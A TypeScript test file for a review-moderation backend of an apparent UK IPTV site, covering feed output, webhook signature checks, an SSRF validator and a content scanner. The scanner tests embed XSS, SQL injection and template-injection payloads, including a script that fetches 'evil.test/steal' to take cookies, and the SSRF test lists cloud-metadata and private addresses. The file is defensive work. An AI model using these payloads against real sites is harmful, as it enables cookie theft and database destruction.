import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  hasUnsafeObjectKeys,
  inspectDiscussionReply,
  inspectDiscussionReview,
  resetReplayNonceCache,
  sanitizePlainText,
  signDiscussionPayload,
  validateSafeExternalFeedUrl,
  verifyDiscussionWebhookSignature,
} from './discussionSecurity';
import {
  buildDirectoryProductFeedJson,
  buildDirectoryProductFeedXml,
} from './productFeed';
import {
  deleteReviewById,
  deleteReviewReplyById,
  getAdminReviewsPayload,
  getPublicReviewsPayload,
  getSeoReviewsPayload,
  ingestDiscussionBatch,
  syncFromExternalDiscussionBoard,
  updateReviewById,
  updateReviewReplyStatus,
  updateReviewStatus,
} from './reviewsEngine';
import type { CustomerReview } from '../src/types/review';

function createTempStorage() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'rb-discussion-test-'));
  return {
    dir,
    storePath: path.join(dir, 'reviews-store.json'),
    uploadsDir: path.join(dir, 'review-uploads'),
    cleanup: () => fs.rmSync(dir, { recursive: true, force: true }),
  };
}

test('Product Feed JSON & XML represent /iptv-uk-1/ as a Product and exclude pending/rejected items', () => {
  const sampleReviews: CustomerReview[] = [
    {
      id: 'rev-pub-1',
      customerName: 'Tamas Onodi',
      city: 'London',
      rating: 5,
      comment: 'Crystal clear 4K Premier League stream on LG OLED & zero buffering.',
      deviceUsed: 'LG OLED 4K TV',
      tvPhotoUrl: '/iptv-uk-1/assets/images/hero_premier_league_1792306503169.jpg',
      status: 'approved',
      createdAt: '2026-12-01T12:00:00.000Z',
      reviewedAt: '2026-12-01T12:15:00.000Z',
      replies: [
        {
          id: 'rep-ok-1',
          reviewId: 'rev-pub-1',
          authorName: 'Liam H.',
          authorLocation: 'Manchester',
          body: 'Same here, Sky Sports UHD worked smoothly all weekend!',
          status: 'approved',
          source: 'discussion-board',
          sourcePlatform: 'UK TV Forum',
          createdAt: '2026-12-02T10:00:00.000Z',
          reviewedAt: '2026-12-02T11:00:00.000Z',
        },
        {
          id: 'rep-pending-2',
          reviewId: 'rev-pub-1',
          authorName: 'Hidden User',
          body: 'This pending reply must never appear in the public feed.',
          status: 'pending',
          source: 'discussion-board',
          createdAt: '2026-12-03T10:00:00.000Z',
          reviewedAt: null,
        },
      ],
    },
    {
      id: 'rev-pending-2',
      customerName: 'Unmoderated User',
      city: 'Leeds',
      rating: 4,
      comment: 'Pending review must never leak to product feed.',
      tvPhotoUrl: '/iptv-uk-1/assets/images/hero_premier_league_1792306503169.jpg',
      status: 'pending',
      createdAt: '2026-12-04T12:00:00.000Z',
      reviewedAt: null,
    },
  ];

  const json = buildDirectoryProductFeedJson({
    origin: 'https://royalbritishiptv.com',
    approvedReviews: sampleReviews,
    summary: { totalApproved: 1, averageRating: 5, fiveStarCount: 1 },
  });

  assert.equal(json.product.id, 'royal-british-iptv-uk-directory');
  assert.equal(json.product.directoryPath, '/iptv-uk-1/');
  assert.equal(json.product.canonicalUrl, 'https://royalbritishiptv.com/iptv-uk-1/');
  assert.equal(json.product.plans.length, 3);
  assert.equal(json.discussionThreads.length, 1);
  assert.equal(json.discussionThreads[0].reviewId, 'rev-pub-1');
  assert.equal(json.discussionThreads[0].replies.length, 1);
  assert.equal(json.discussionThreads[0].replies[0].id, 'rep-ok-1');
  assert.equal(
    json.federation.endpoints.ingestWebhookPost,
    'https://royalbritishiptv.com/iptv-uk-1/api/discussion/ingest'
  );

  const xml = buildDirectoryProductFeedXml({
    origin: 'https://royalbritishiptv.com',
    approvedReviews: sampleReviews,
    summary: { totalApproved: 1, averageRating: 5, fiveStarCount: 1 },
  });
  assert.match(xml, /<productId>royal-british-iptv-uk-directory<\/productId>/);
  assert.match(xml, /LG OLED &amp; zero buffering/);
  assert.match(xml, /Sky Sports UHD worked smoothly all weekend!/);
  assert.doesNotMatch(xml, /Pending review must never leak/);
  assert.doesNotMatch(xml, /This pending reply must never appear/);
});

test('HMAC-SHA256 webhook verification enforces secret, integrity, freshness, and replay protection', () => {
  resetReplayNonceCache();
  const secret = 'super-secure-bridge-secret-123456';
  const rawBody = JSON.stringify({ reviews: [], replies: [] });
  const now = 1_760_000_000_000;
  const ts = String(now);
  const sig = signDiscussionPayload(rawBody, ts, secret);

  // 1. Valid signed request passes
  const valid = verifyDiscussionWebhookSignature({
    rawBody,
    signatureHeader: sig,
    timestampHeader: ts,
    nonceHeader: 'nonce-abc-1',
    secret,
    nowMs: now + 2000,
  });
  assert.equal(valid.ok, true);

  // 2. Identical replay rejected
  const replay = verifyDiscussionWebhookSignature({
    rawBody,
    signatureHeader: sig,
    timestampHeader: ts,
    nonceHeader: 'nonce-abc-1',
    secret,
    nowMs: now + 3000,
  });
  assert.equal(replay.ok, false);
  assert.match(replay.error || '', /replay/i);

  // 3. Tampered body rejected
  const tampered = verifyDiscussionWebhookSignature({
    rawBody: JSON.stringify({ reviews: [{ tampered: true }] }),
    signatureHeader: sig,
    timestampHeader: ts,
    nonceHeader: 'nonce-abc-2',
    secret,
    nowMs: now + 4000,
  });
  assert.equal(tampered.ok, false);

  // 4. Stale timestamp (>5 mins) rejected
  const staleTs = String(now - 6 * 60 * 1000);
  const staleSig = signDiscussionPayload(rawBody, staleTs, secret);
  const expired = verifyDiscussionWebhookSignature({
    rawBody,
    signatureHeader: staleSig,
    timestampHeader: staleTs,
    nonceHeader: 'nonce-abc-3',
    secret,
    nowMs: now,
  });
  assert.equal(expired.ok, false);
  assert.match(expired.error || '', /expired|replay/i);
});

test('Heavy content security scanner blocks XSS, SQLi, NoSQL, template injection, links, and hotlinked photos', () => {
  // NoSQL & prototype pollution key checks
  assert.equal(hasUnsafeObjectKeys({ comment: { $gt: '' } }), true);
  assert.equal(hasUnsafeObjectKeys(JSON.parse('{"__proto__":{"polluted":true}}')), true);
  assert.equal(hasUnsafeObjectKeys({ customerName: 'Oliver', rating: 5 }), false);

  // Bidi / zero-width stripping
  const cleaned = sanitizePlainText('Great\u202E stream\u200B quality!', 100);
  assert.equal(cleaned, 'Great stream quality!');

  // XSS blocked
  const xss = inspectDiscussionReply({
    reviewId: 'rev-1',
    authorName: 'Attacker',
    body: 'Nice service <script>alert(document.cookie)</script>!',
  });
  assert.equal(xss.allowed, false);
  assert.equal(xss.audit.verdict, 'blocked');

  // Event handler XSS blocked
  const imgXss = inspectDiscussionReply({
    reviewId: 'rev-1',
    authorName: 'Attacker',
    body: '<img src=x onerror=alert(1)> looks great',
  });
  assert.equal(imgXss.allowed, false);

  // SQLi blocked
  const sqli = inspectDiscussionReply({
    reviewId: 'rev-1',
    authorName: 'SqlBot',
    body: "Nice channels' OR '1'='1; DROP TABLE reviews;--",
  });
  assert.equal(sqli.allowed, false);

  // Template injection blocked
  const ssti = inspectDiscussionReply({
    reviewId: 'rev-1',
    authorName: 'TemplateBot',
    body: 'Testing template execution {{7*7}} in comment',
  });
  assert.equal(ssti.allowed, false);

  // External link spam blocked
  const linkSpam = inspectDiscussionReply({
    reviewId: 'rev-1',
    authorName: 'Spammer',
    body: 'Check cheaper streams at https://evil-phish.example/deal now!',
  });
  assert.equal(linkSpam.allowed, false);

  // Hotlinked external photo URL blocked on review
  const hotlink = inspectDiscussionReview({
    customerName: 'Oliver Bennett',
    city: 'London',
    rating: 5,
    comment: 'Super fast 4K channels with no buffering during Premier League games.',
    tvPhotoDataUrl: 'https://tracker.evil.example/pixel.png',
  });
  assert.equal(hotlink.allowed, false);

  // Excessive ALL CAPS spam quarantined (not auto-clean)
  const shouty = inspectDiscussionReply({
    reviewId: 'rev-1',
    authorName: 'Callum',
    body: 'AMAZING STREAMING SERVICE WORKS SO WELL ON MY FIRE TV STICK EVERY SINGLE MATCH!!!',
  });
  assert.equal(shouty.allowed, true);
  assert.equal(shouty.audit.verdict, 'quarantined');

  // Genuine clean review & reply pass as clean
  const cleanReview = inspectDiscussionReview({
    customerName: 'Hannah Clarke',
    city: 'Bristol',
    rating: 5,
    comment: 'Switched two weeks ago for Sky Sports UHD and TNT Sports, rock solid 60fps on Apple TV.',
    deviceUsed: 'Apple TV 4K',
    sourcePlatform: 'UK Cordcutters Board',
  });
  assert.equal(cleanReview.allowed, true);
  assert.equal(cleanReview.audit.verdict, 'clean');
  assert.equal(cleanReview.audit.riskScore, 0);

  const cleanReply = inspectDiscussionReply({
    reviewId: 'rev-1',
    authorName: 'Gareth Evans',
    authorLocation: 'Cardiff',
    body: 'Did you use TiviMate or IPTV Smarters on your TV? Looking to set up mine tonight.',
    sourcePlatform: 'UK Cordcutters Board',
  });
  assert.equal(cleanReply.allowed, true);
  assert.equal(cleanReply.audit.verdict, 'clean');
});

test('SSRF validator blocks HTTP, loopback, RFC1918, cloud metadata, and unapproved hosts', () => {
  const blockedUrls = [
    'http://discuss.example.com/feed.json',
    'https://127.0.0.1/feed.json',
    'https://localhost:3000/feed.json',
    'https://169.254.169.254/latest/meta-data/',
    'https://10.0.0.5/internal.json',
    'https://192.168.1.10/feed.json',
    'https://[::1]/feed.json',
    'https://user:pass@discuss.example.com/feed.json',
  ];
  for (const url of blockedUrls) {
    const res = validateSafeExternalFeedUrl(url);
    assert.equal(res.ok, false, `Expected SSRF validator to block: ${url}`);
  }

  // Host allowlist enforcement
  const wrongHost = validateSafeExternalFeedUrl(
    'https://untrusted.other.org/feed.json',
    'discuss.royalbritish.uk'
  );
  assert.equal(wrongHost.ok, false);

  const validHost = validateSafeExternalFeedUrl(
    'https://discuss.royalbritish.uk/api/reviews-feed.json',
    'discuss.royalbritish.uk'
  );
  assert.equal(validHost.ok, true);
});

test('End-to-end pull sync + reply moderation + tombstone deletion prevent re-sync resurrection', async () => {
  const tmp = createTempStorage();
  try {
    const initialPublic = getPublicReviewsPayload({
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });
    assert.ok(initialPublic.reviews.length >= 1);
    const targetReviewId = initialPublic.reviews[0].id;

    // Mock external discussion board returning 1 clean review, 1 clean reply, and 1 XSS attack reply
    const mockFetch: typeof fetch = async () =>
      new Response(
        JSON.stringify({
          reviews: [
            {
              externalId: 'board-rev-901',
              customerName: 'Daniel Hughes',
              city: 'Newcastle',
              rating: 5,
              comment: 'Watched the entire Premier League Sunday double-header in 4K without a single stutter.',
              deviceUsed: 'Firestick 4K Max',
              sourcePlatform: 'British TV Discussion',
            },
          ],
          replies: [
            {
              externalId: 'board-rep-501',
              reviewId: targetReviewId,
              authorName: 'Sophie Turner',
              authorLocation: 'Glasgow',
              body: 'Thanks for sharing your TV setup photo, I just subscribed on my Samsung TV and it works great!',
              sourcePlatform: 'British TV Discussion',
            },
            {
              externalId: 'board-rep-evil',
              reviewId: targetReviewId,
              authorName: 'BadActor',
              body: '<script>fetch("https://evil.test/steal")</script> steal cookies',
              sourcePlatform: 'British TV Discussion',
            },
          ],
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );

    const syncRes = await syncFromExternalDiscussionBoard({
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
      feedUrlOverride: 'https://discuss.royalbritish.uk/feed.json',
      allowedHostsEnv: 'discuss.royalbritish.uk',
      fetchImpl: mockFetch,
      autoApproveClean: false,
    });

    assert.equal(syncRes.ok, true);
    assert.equal(syncRes.result?.scanned, 3);
    assert.equal(syncRes.result?.acceptedReviews.length, 1);
    assert.equal(syncRes.result?.acceptedReplies.length, 1);
    assert.equal(syncRes.result?.blocked.length, 1);

    const pendingReplyId = syncRes.result!.acceptedReplies[0].id;
    const pendingReviewId = syncRes.result!.acceptedReviews[0].id;

    // Pending reply must NOT appear publicly before admin approval
    const beforeApprove = getPublicReviewsPayload({
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });
    const pubBefore = beforeApprove.reviews.find((r) => r.id === targetReviewId);
    assert.equal(pubBefore?.replies?.length || 0, 0);

    // Admin sees pending reply counter
    const adminBefore = getAdminReviewsPayload({
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });
    assert.equal(adminBefore.counts.pendingReplies, 1);

    // Approve both forum review and forum reply
    const approvedForumReview = updateReviewStatus(pendingReviewId, 'approved', {
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });
    assert.equal(approvedForumReview.ok, true);
    assert.equal(approvedForumReview.review?.showOnLanding, false);

    const approvedReplyRes = updateReviewReplyStatus(targetReviewId, pendingReplyId, 'approved', {
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });
    assert.equal(approvedReplyRes.ok, true);

    // 1. Landing page payload (getPublicReviewsPayload) MUST exclude external forum reviews AND forum replies!
    const afterApproveLanding = getPublicReviewsPayload({
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });
    assert.equal(
      afterApproveLanding.reviews.some((r) => r.id === pendingReviewId),
      false,
      'External forum review must NOT appear on landing page by default'
    );
    const pubLandingTarget = afterApproveLanding.reviews.find((r) => r.id === targetReviewId);
    assert.equal(
      pubLandingTarget?.replies?.length || 0,
      0,
      'Landing page cards must NOT display external forum replies'
    );

    // 2. SEO archive payload (getSeoReviewsPayload) MUST include BOTH the approved forum review AND approved forum reply!
    const afterApproveSeo = getSeoReviewsPayload({
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });
    assert.equal(
      afterApproveSeo.reviews.some((r) => r.id === pendingReviewId),
      true,
      'Approved forum review MUST appear in SEO archive/feeds payload'
    );
    const seoTarget = afterApproveSeo.reviews.find((r) => r.id === targetReviewId);
    assert.equal(seoTarget?.replies?.length, 1);
    assert.equal(seoTarget?.replies?.[0].authorName, 'Sophie Turner');

    // 3. Separate Admin Landing Page toggle lets owner promote/demote any review independently of SEO!
    const toggleOn = updateReviewById(
      pendingReviewId,
      { showOnLanding: true },
      { storePath: tmp.storePath, uploadsDir: tmp.uploadsDir }
    );
    assert.equal(toggleOn.ok, true);
    assert.equal(
      getPublicReviewsPayload({ storePath: tmp.storePath, uploadsDir: tmp.uploadsDir }).reviews.some(
        (r) => r.id === pendingReviewId
      ),
      true
    );

    const toggleOff = updateReviewById(
      pendingReviewId,
      { showOnLanding: false },
      { storePath: tmp.storePath, uploadsDir: tmp.uploadsDir }
    );
    assert.equal(toggleOff.ok, true);
    assert.equal(
      getPublicReviewsPayload({ storePath: tmp.storePath, uploadsDir: tmp.uploadsDir }).reviews.some(
        (r) => r.id === pendingReviewId
      ),
      false
    );
    assert.equal(
      getSeoReviewsPayload({ storePath: tmp.storePath, uploadsDir: tmp.uploadsDir }).reviews.some(
        (r) => r.id === pendingReviewId
      ),
      true
    );

    // Manually delete synced review & reply -> re-sync must NOT resurrect them (tombstoned)
    deleteReviewById(pendingReviewId, { storePath: tmp.storePath, uploadsDir: tmp.uploadsDir });
    deleteReviewReplyById(targetReviewId, pendingReplyId, {
      storePath: tmp.storePath,
      uploadsDir: tmp.uploadsDir,
    });

    const reingest = ingestDiscussionBatch(
      {
        reviews: [
          {
            externalId: 'board-rev-901',
            customerName: 'Daniel Hughes',
            city: 'Newcastle',
            rating: 5,
            comment: 'Watched the entire Premier League Sunday double-header in 4K without a single stutter.',
          },
        ],
        replies: [
          {
            externalId: 'board-rep-501',
            reviewId: targetReviewId,
            authorName: 'Sophie Turner',
            body: 'Thanks for sharing your TV setup photo, I just subscribed on my Samsung TV and it works great!',
          },
        ],
      },
      { storePath: tmp.storePath, uploadsDir: tmp.uploadsDir }
    );
    assert.equal(reingest.acceptedReviews.length, 0);
    assert.equal(reingest.acceptedReplies.length, 0);
    assert.equal(reingest.duplicatesSkipped, 2);
  } finally {
    tmp.cleanup();
  }
});
